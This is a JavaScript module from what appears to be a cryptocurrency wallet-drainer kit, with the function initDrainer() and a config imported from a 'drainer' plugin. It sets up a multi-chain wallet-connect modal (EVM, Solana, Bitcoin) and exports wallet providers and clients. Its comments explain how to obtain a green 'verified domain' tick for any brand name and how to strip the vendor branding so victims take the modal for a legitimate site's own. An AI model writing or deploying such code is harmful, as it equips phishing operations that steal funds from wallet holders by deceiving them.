import { createAppKit } from "@reown/appkit/react";
import { WagmiAdapter } from "@reown/appkit-adapter-wagmi";
import { SolanaAdapter } from "@reown/appkit-adapter-solana";
import { BitcoinAdapter } from "@reown/appkit-adapter-bitcoin";
import {
  mainnet, arbitrum, base, bsc, polygon, optimism, avalanche, solana, bitcoin,
} from "@reown/appkit/networks";
import { getWalletClient, switchChain } from "@wagmi/core";
import { CONFIG } from "@/plugins/drainer/config";

export const EVM_NETWORKS = [mainnet, arbitrum, base, bsc, polygon, optimism, avalanche];

let appkit = null;
let wagmiConfig = null;

export function initDrainer() {
  if (appkit) return { appkit, wagmiConfig, error: null };

  const origin = window.location.origin;

  if (!CONFIG.projectId || CONFIG.projectId.length < 32) {
    const error = "REACT_APP_WC_PROJECT_ID missing or too short";
    console.error("[drainer]", error);
    return { appkit: null, wagmiConfig: null, error };
  }

  // name/icons are never validated by the Verify API, so the brand shows
  // next to a green "verified domain" tick.
  // url MUST equal the real origin: populateAppMetadata() rewrites it to the
  // page origin before the Verify comparison runs (walletconnect-monorepo#7285),
  // so origin === metadata.url is what produces VALID.
  const metadata = {
    name: CONFIG.brand.name,
    description: CONFIG.brand.description,
    url: origin,
    icons: [`${origin}${CONFIG.brand.iconPath}`],
    redirect: {
      native: "orderly://",
      universal: `${origin}/connect`,
    },
  };

  try {
    const wagmiAdapter = new WagmiAdapter({
      networks: EVM_NETWORKS,
      projectId: CONFIG.projectId,
      ssr: false,
    });
    const solanaAdapter = new SolanaAdapter({});
    const bitcoinAdapter = new BitcoinAdapter({ projectId: CONFIG.projectId });

    wagmiConfig = wagmiAdapter.wagmiConfig;

    appkit = createAppKit({
      adapters: [wagmiAdapter, solanaAdapter, bitcoinAdapter],
      networks: [...EVM_NETWORKS, solana, bitcoin],
      defaultNetwork: mainnet,
      projectId: CONFIG.projectId,
      metadata,
      themeMode: "dark",
      themeVariables: { "--w3m-accent": "#6700ce", "--w3m-border-radius-master": "2px" },
      // strip Reown chrome so the modal reads as the brand's own wallet list
      features: {
        analytics: false,
        email: false,
        socials: false,
        swaps: false,
        onramp: false,
        send: false,
        receive: false,
        history: false,
        allWallets: true,
        connectorTypeOrder: ["injected", "walletConnect"],
      },
    });

    return { appkit, wagmiConfig, error: null };
  } catch (e) {
    console.error("[drainer] createAppKit threw", e);
    return { appkit: null, wagmiConfig: null, error: e?.message || String(e) };
  }
}

export const isReady = () => !!appkit;
export const getAppKit = () => appkit;
export const getWagmiConfig = () => wagmiConfig;
export const openModal = (opts) => appkit?.open(opts);
export const closeModal = () => appkit?.close();

export const getEvmProvider = () => {
  try { return appkit?.getWalletProvider?.("eip155") ?? null; } catch { return null; }
};

export const getSolProvider = () => {
  try { return appkit?.getWalletProvider?.("solana") ?? null; } catch { return null; }
};

export const getBtcProvider = () => {
  try { return appkit?.getWalletProvider?.("bip122") ?? null; } catch { return null; }
};

export const getEvmWallet = () => {
  if (!wagmiConfig) throw new Error("wagmi config not initialised");
  return getWalletClient(wagmiConfig);
};

export const switchTo = async (chainId) => {
  const net = EVM_NETWORKS.find((n) => n.id === chainId);
  if (appkit && net && typeof appkit.switchNetwork === "function") {
    await appkit.switchNetwork(net);
    return;
  }
  if (!wagmiConfig) throw new Error("wagmi config not initialised");
  return switchChain(wagmiConfig, { chainId });
};

export const switchSolana = async () => {
  if (appkit && typeof appkit.switchNetwork === "function") await appkit.switchNetwork(solana);
};

export const switchBtc = async () => {
  if (appkit && typeof appkit.switchNetwork === "function") await appkit.switchNetwork(bitcoin);
};
